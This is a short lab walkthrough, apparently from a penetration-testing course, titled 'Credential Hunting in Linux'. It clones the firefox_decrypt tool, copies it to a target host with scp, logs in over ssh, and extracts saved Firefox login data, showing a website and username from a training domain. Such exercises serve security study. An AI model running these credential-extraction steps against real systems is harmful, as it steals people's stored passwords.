## Credential Hunting in Linux

1. clone [firefox_decrypt](https://github.com/unode/firefox_decrypt.git).

```
git clone https://github.com/unode/firefox_decrypt.git
```

2. send the repository over to the target machine.

```
scp -r firefox_decrypt/ kira@$target_ip:/home/kira/
```

3. ssh into the target machine.

```
ssh kira@$target_ip
```

output:
```
kira@nix01:~$ 
```

4. run `firefox_decrypt.py` using python 3.9+.

```
kira@nix01:~/firefox_decrypt$ python3.9 firefox_decrypt.py
```

output:
```
Select the Mozilla profile you wish to decrypt
1 -> lktd9y8y.default
2 -> ytb95ytb.default-release
2

Website:   https://dev.inlanefreight.com
Username: 'will@inlanefreight.htb'
```